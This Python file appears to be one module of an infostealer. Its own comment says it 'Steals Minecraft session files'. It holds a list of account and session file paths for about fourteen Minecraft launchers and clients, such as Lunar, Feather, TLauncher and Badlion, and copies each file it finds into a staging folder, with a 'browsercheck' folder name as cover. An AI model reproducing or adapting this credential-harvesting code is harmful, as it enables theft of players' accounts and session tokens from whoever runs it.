import os, shutil
from utils import shadow_copy
from pythoncom import CoInitialize


class Minecraft:
    def __init__(self, mainTempPath: str = "/") -> None:
        self.ROAMING = os.getenv("appdata")
        self.folderPath = mainTempPath + "/Minecraft"
        try:
            shutil.rmtree(self.folderPath)
        except Exception as e:
            ...
        os.mkdir(self.folderPath)

    def start(self) -> None: # Steals Minecraft session files
        CoInitialize()
        try:
            userProfile = os.getenv("userprofile")
            minecraftPaths = {
                "Intent" : os.path.join(userProfile, "intentlauncher", "launcherconfig"),
                "Lunar" : os.path.join(userProfile, ".lunarclient", "settings", "game", "accounts.json"),
                "TLauncher" : os.path.join(self.ROAMING, ".minecraft", "TlauncherProfiles.json"),
                "Feather" : os.path.join(self.ROAMING, ".feather", "accounts.json"),
                "Meteor" : os.path.join(self.ROAMING, ".minecraft", "meteor-client", "accounts.nbt"),
                "Impact" : os.path.join(self.ROAMING, ".minecraft", "Impact", "alts.json"),
                "Novoline" : os.path.join(self.ROAMING, ".minectaft", "Novoline", "alts.novo"),
                "CheatBreakers" : os.path.join(self.ROAMING, ".minecraft", "cheatbreaker_accounts.json"),
                "Microsoft Store" : os.path.join(self.ROAMING, ".minecraft", "launcher_accounts_microsoft_store.json"),
                "Rise" : os.path.join(self.ROAMING, ".minecraft", "Rise", "alts.txt"),
                "Rise (Intent)" : os.path.join(userProfile, "intentlauncher", "Rise", "alts.txt"),
                "Paladium" : os.path.join(self.ROAMING, "paladium-group", "accounts.json"),
                "PolyMC" : os.path.join(self.ROAMING, "PolyMC", "accounts.json"),
                "Badlion" : os.path.join(self.ROAMING, "Badlion Client", "accounts.json"),
            }
            count = 0
            for name, path in minecraftPaths.items():
                if os.path.isfile(path):
                    count += 1
                    try:
                        shadow_copy(path, os.path.join(self.folderPath, os.path.basename(path)))
                    except:
                        continue
            return count
        except:
            return 0
        


if __name__ == "__main__":
    mc = Minecraft("browsercheck")